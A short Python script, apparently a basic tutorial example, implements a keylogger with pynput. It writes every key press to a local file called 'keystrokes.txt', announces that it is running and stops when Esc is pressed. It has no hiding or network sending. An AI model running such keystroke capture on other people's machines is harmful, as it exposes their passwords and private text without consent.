import pynput.keyboard

def on_key_press(key):
    """
    This function is called every time a key is pressed.
    It logs the key press to a file.
    """
    try:
        # Get the character of the key pressed
        char = str(key.char)
        with open("keystrokes.txt", "a") as f:
            f.write(char)
    except AttributeError:
        # Handle special keys (like space, enter, shift)
        special_key = str(key)
        with open("keystrokes.txt", "a") as f:
            f.write(f" [{special_key}] ")

def on_key_release(key):
    """
    This function is called every time a key is released.
    It is used to stop the keylogger when the 'esc' key is pressed.
    """
    if key == pynput.keyboard.Key.esc:
        # Stop listener
        return False

def start_keylogger():
    """
    Sets up and starts the keylogger listener.
    """
    print("Starting keylogger... Press 'Esc' to stop.")
    
    # Create a keyboard listener
    with pynput.keyboard.Listener(on_press=on_key_press, on_release=on_key_release) as listener:
        listener.join()
        
    print("Keylogger stopped.")

if __name__ == "__main__":
    start_keylogger()